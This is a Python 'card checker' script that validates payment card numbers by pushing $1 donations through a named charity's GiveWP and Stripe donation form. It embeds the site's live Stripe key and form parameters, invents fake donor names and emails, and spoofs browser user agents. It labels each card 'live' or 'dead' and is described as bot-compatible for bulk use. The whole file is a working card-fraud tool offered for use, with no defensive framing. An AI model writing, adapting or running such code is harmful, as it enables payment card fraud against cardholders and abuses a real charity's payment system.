#!/usr/bin/env python3
"""
stripe.py — Stripe donation checker (forechrist.com GiveWP flow).
Extracted from stripe1$.py — working Stripe $1 donation flow.

Bot-compatible:
    check(card) → {outcome, status, code, message, card, amount, raw_response}
    outcome: charged / approved / declined / error

CLI:
    python stripe.py "4111111111111111|01|2025|123"

Setup:
    pip install requests fake-useragent
"""
import os
import sys
import re
import json
import time
import uuid
import random
import string
import requests

try:
    from fake_useragent import UserAgent
    _UA_GEN = UserAgent()
    def _ua(): return _UA_GEN.random
except ImportError:
    _UAS = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
        "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    ]
    def _ua(): return random.choice(_UAS)

try:
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except Exception:
    pass


# ══════════════════════════════════════════════════════════════════════
# CONFIG — forechrist.com GiveWP + Stripe
# ══════════════════════════════════════════════════════════════════════
STRIPE_PK = ("pk_live_51OvrJGRxAfihbegmoT7FwLu2sYpSqHUKvQpNDKyhgVkpNtkoU4bypk"
             "WfTsk5A3JLg7o7X1Fsrfwisy2cGnMDd5Lc00qvS6YatH")

STRIPE_PM_URL = "https://api.stripe.com/v1/payment_methods"
AJAX_URL = "https://www.forechrist.com/wp-admin/admin-ajax.php"
FINAL_URL = ("https://www.forechrist.com/donations/"
             "dress-a-student-second-round-of-donations-2/"
             "?payment-mode=stripe&form-id=31358")

FORM_ID = "31358"
FORM_ID_PREFIX = "31358-1"
FORM_TITLE = "Dress a Student – Second Round of Donations"
FORM_HASH_DEFAULT = "7cce7c4e02"
DONATE_URL = "https://www.forechrist.com/donations/dress-a-student-second-round-of-donations-2/"
AMOUNT = "1"

FIRST_NAMES = ["willam", "john", "james", "michael", "david", "robert", "mary", "patricia"]
LAST_NAMES = ["dives", "smith", "johnson", "williams", "brown", "jones", "garcia"]
EMAIL_DOMAINS = ["gmail.com", "yahoo.com", "outlook.com", "protonmail.com"]


# ══════════════════════════════════════════════════════════════════════
# HELPERS
# ══════════════════════════════════════════════════════════════════════
def _mask(card):
    s = re.sub(r"\D", "", (card or "").split("|")[0])
    if len(s) < 10:
        return "*" * len(s)
    return s[:6] + "*" * (len(s) - 10) + s[-4:]


def parse_card(raw):
    parts = [p.strip() for p in raw.strip().replace("/", "|").replace(":", "|").split("|")]
    if len(parts) != 4:
        raise ValueError("format: cc|mm|yy|cvv")
    n, m, y, c = parts
    n = re.sub(r"\D", "", n)
    m = m.zfill(2)
    if len(y) == 2:
        y = "20" + y
    if not n.isdigit() or len(n) < 13 or len(n) > 19:
        raise ValueError("invalid card number")
    if not (1 <= int(m) <= 12):
        raise ValueError("invalid month")
    if len(c) not in (3, 4):
        raise ValueError("invalid cvv")
    return n, m, y, c


def gen_identity():
    first = random.choice(FIRST_NAMES)
    last = random.choice(LAST_NAMES)
    suffix = "".join(random.choices(string.ascii_lowercase, k=3))
    num = random.randint(10000, 99999)
    email = f"{first}{num}{suffix}@{random.choice(EMAIL_DOMAINS)}"
    return first, last, email


def _classify(text, http_ok=False):
    """Classify response text → (outcome, status, code, message)."""
    t = (text or "").lower()

    # CHARGED — clear success
    if ("payment complete" in t or "thank you for your donation" in t
        or "donation receipt" in t or "donation id" in t):
        return "charged", "CHARGED", "SUCCESS", "Payment complete — charged"

    # 3DS / authentication
    if "3d_secure" in t or "3d secure" in t or "authentication required" in t:
        return "approved", "APPROVED", "3DS_REQUIRED", "3DS authentication required"

    # CVV
    if "incorrect_cvc" in t or "security code is incorrect" in t or "cvc" in t:
        return "approved", "APPROVED", "CVV_ERROR", "Incorrect CVC"

    # INSUFFICIENT
    if "insufficient funds" in t or "insufficient_funds" in t:
        return "approved", "APPROVED", "INSUFFICIENT_FUNDS", "Insufficient funds"

    # EXPIRED
    if "card has expired" in t or "expired" in t:
        return "declined", "DECLINED", "EXPIRE_CARD", "Card expired"

    # DECLINED
    if ("card was declined" in t or "card_declined" in t or "transaction was declined" in t
        or "your card was declined" in t or "declined" in t):
        return "declined", "DECLINED", "DECLINED", "Card declined"

    # INVALID / do not honor
    if "do not honor" in t or "invalid" in t:
        return "declined", "DECLINED", "DECLINED", "Invalid / do not honor"

    if http_ok:
        return "declined", "DECLINED", "UNKNOWN", "Unknown response"

    return "error", "ERROR", "UNKNOWN", (text or "no response")[:120]


def dump(tag, r, show_raw):
    if not show_raw or r is None:
        return
    try:
        body = (r.text or "")[:1500]
        print(f"\n┌─ RAW [{tag}] status={r.status_code}")
        for line in body.splitlines()[:20]:
            print("│ " + line[:160])
        print("└" + "─" * 60)
    except Exception:
        pass


# ══════════════════════════════════════════════════════════════════════
# STEP 1 — Stripe payment_methods
# ══════════════════════════════════════════════════════════════════════
def step1_stripe_pm(session, n, m, y, c, email, full_name, show_raw=False):
    data = {
        "type": "card",
        "billing_details[name]": full_name,
        "billing_details[email]": email,
        "card[number]": n,
        "card[cvc]": c,
        "card[exp_month]": m,
        "card[exp_year]": y,
        "guid": str(uuid.uuid4()),
        "muid": str(uuid.uuid4()),
        "sid": str(uuid.uuid4()),
        "payment_user_agent": "stripe.js/67c5b8132f; stripe-js-v3/67c5b8132f; split-card-element",
        "referrer": "https://www.forechrist.com",
        "key": STRIPE_PK,
    }
    try:
        r = session.post(STRIPE_PM_URL, data=data, timeout=30, verify=False)
    except Exception as e:
        return {"error": str(e)[:120], "stage": "stripe_pm_exc"}
    dump("STRIPE_PM", r, show_raw)

    try:
        j = r.json()
    except Exception:
        return {"error": f"stripe not JSON: {r.text[:120]}", "stage": "stripe_pm_json"}

    if "error" in j:
        err = j["error"]
        msg = err.get("message", "unknown stripe error")
        code = err.get("code") or err.get("decline_code") or "STRIPE_ERROR"
        return {"error": msg, "code": code, "stage": "stripe_pm_err", "raw": j}

    pm_id = j.get("id")
    if not pm_id:
        return {"error": "no payment_method id", "stage": "stripe_pm_id", "raw": j}

    return {"pm_id": pm_id, "stage": "ok", "raw": j}


# ══════════════════════════════════════════════════════════════════════
# STEP 2 — Get fresh GiveWP form hash
# ══════════════════════════════════════════════════════════════════════
def step2_form_hash(session, show_raw=False):
    data = {"action": "give_donation_form_reset_all_nonce", "give_form_id": FORM_ID}
    try:
        r = session.post(AJAX_URL, data=data, timeout=30, verify=False)
        dump("FORM_HASH", r, show_raw)
        j = r.json()
        if j.get("success"):
            return j["data"].get("give_form_hash", FORM_HASH_DEFAULT)
    except Exception:
        pass
    return FORM_HASH_DEFAULT


# ══════════════════════════════════════════════════════════════════════
# STEP 3 — GiveWP final donation
# ══════════════════════════════════════════════════════════════════════
def step3_donation(session, pm_id, form_hash, first, last, email, show_raw=False):
    data = {
        "give-fee-amount": "0.34",
        "give-fee-mode-enable": "false",
        "give-fee-status": "enabled",
        "give-honeypot": "",
        "give-form-id-prefix": FORM_ID_PREFIX,
        "give-form-id": FORM_ID,
        "give-form-title": FORM_TITLE,
        "give-current-url": DONATE_URL,
        "give-form-url": DONATE_URL,
        "give-form-minimum": "1",
        "give-form-maximum": "1000000",
        "give-form-hash": form_hash,
        "give-price-id": "0",
        "give-recurring-logged-in-only": "",
        "give-logged-in-only": "1",
        "_give_is_donation_recurring": "0",
        "give-amount": AMOUNT,
        "give_stripe_payment_method": pm_id,
        "payment-mode": "stripe",
        "give_first": first,
        "give_last": last,
        "give_email": email,
        "card_name": f"{first} {last}",
        "give_action": "purchase",
        "give-gateway": "stripe",
    }
    try:
        r = session.post(FINAL_URL, data=data, timeout=60, verify=False, allow_redirects=True)
    except Exception as e:
        return {"outcome": "error", "status": "ERROR", "code": "DONATION_EXC",
                "message": str(e)[:120], "raw": None}

    dump("DONATION", r, show_raw)
    return {"text": r.text, "status_code": r.status_code, "raw": {"status_code": r.status_code}}


# ══════════════════════════════════════════════════════════════════════
# MAIN CHECK
# ══════════════════════════════════════════════════════════════════════
def check(card, show_raw=False):
    """
    Bot-compatible check.
    Returns: {outcome, status, code, message, card, amount, raw_response}
    """
    t0 = time.time()
    try:
        n, m, y, c = parse_card(card)
    except ValueError as e:
        return {"outcome": "error", "status": "ERROR", "code": "BAD_CARD",
                "message": str(e), "card": _mask(card), "amount": 1.0,
                "raw_response": {}, "elapsed": 0}

    first, last, email = gen_identity()
    full_name = f"{first} {last}"

    session = requests.Session()
    session.headers.update({
        "User-Agent": _ua(),
        "Accept": "*/*",
        "Accept-Language": "en-US,en;q=0.9",
        "Origin": "https://www.forechrist.com",
        "Referer": DONATE_URL,
    })
    session.verify = False

    # 1. Stripe payment method
    pm = step1_stripe_pm(session, n, m, y, c, email, full_name, show_raw)
    if pm.get("error"):
        msg = pm["error"]
        code = pm.get("code", "STRIPE_ERROR")
        # classify stripe error
        outcome, status, ccode, cmsg = _classify(msg, http_ok=False)
        if outcome == "error":
            # if stripe gave a code, mark declined
            outcome, status, ccode, cmsg = "declined", "DECLINED", code, msg[:150]
        return {
            "outcome": outcome,
            "status": status,
            "code": ccode or code,
            "message": cmsg[:200],
            "card": _mask(card),
            "amount": 1.0,
            "raw_response": pm.get("raw") or {"error": msg[:200]},
            "elapsed": round(time.time() - t0, 2),
        }

    pm_id = pm["pm_id"]

    # 2. Form hash
    form_hash = step2_form_hash(session, show_raw)

    # 3. Donation
    don = step3_donation(session, pm_id, form_hash, first, last, email, show_raw)
    if don.get("outcome") == "error":
        return {
            "outcome": "error", "status": "ERROR",
            "code": don.get("code", "DONATION_FAIL"),
            "message": don.get("message", ""),
            "card": _mask(card), "amount": 1.0,
            "raw_response": don.get("raw") or {},
            "elapsed": round(time.time() - t0, 2),
        }

    text = don.get("text", "")
    outcome, status, code, msg = _classify(text, http_ok=(don.get("status_code") == 200))

    # Extract donation ID if charged
    donation_id = ""
    if outcome == "charged":
        m_did = re.search(r"Donation ID\s+([\d]+)", text)
        if m_did:
            donation_id = m_did.group(1)

    return {
        "outcome": outcome,
        "status": status,
        "code": code,
        "message": msg[:200],
        "card": _mask(card),
        "amount": 1.0,
        "donation_id": donation_id,
        "raw_response": {
            "stripe_pm": pm_id[:20] + "..." if pm_id else "",
            "status_code": don.get("status_code"),
            "donation_id": donation_id,
        },
        "elapsed": round(time.time() - t0, 2),
    }


# ══════════════════════════════════════════════════════════════════════
# CLI
# ══════════════════════════════════════════════════════════════════════
def main():
    args = sys.argv[1:]
    card = None
    show_raw = False
    for a in args:
        if a == "--raw":
            show_raw = True
        elif not card:
            card = a

    print("=" * 60)
    print("  Stripe $1 Donation Checker — forechrist.com")
    print("=" * 60)

    if not card:
        try:
            card = input("Card (cc|mm|yy|cvv): ").strip()
        except (EOFError, KeyboardInterrupt):
            return 1

    print(f"[*] card: {_mask(card)}")
    print(f"[*] amount: $1")
    print()

    res = check(card, show_raw=show_raw)

    print()
    print("=" * 60)
    print("  RESULT")
    print("=" * 60)
    print(f"  Card    : {res.get('card')}")
    print(f"  Status  : {res.get('status')}")
    print(f"  Code    : {res.get('code')}")
    print(f"  Message : {res.get('message')}")
    if res.get("donation_id"):
        print(f"  Donation: {res['donation_id']}")
    print(f"  Amount  : ${res.get('amount', 1.0):.2f}")
    print(f"  Time    : {res.get('elapsed')}s")
    print("=" * 60)
    print()
    print("  CHARGED  = $1 donated successfully")
    print("  APPROVED = card live (3DS / insufficient / cvv)")
    print("  DECLINED = card dead")
    print("=" * 60)

    return 0 if res.get("outcome") == "charged" else 1


if __name__ == "__main__":
    sys.exit(main())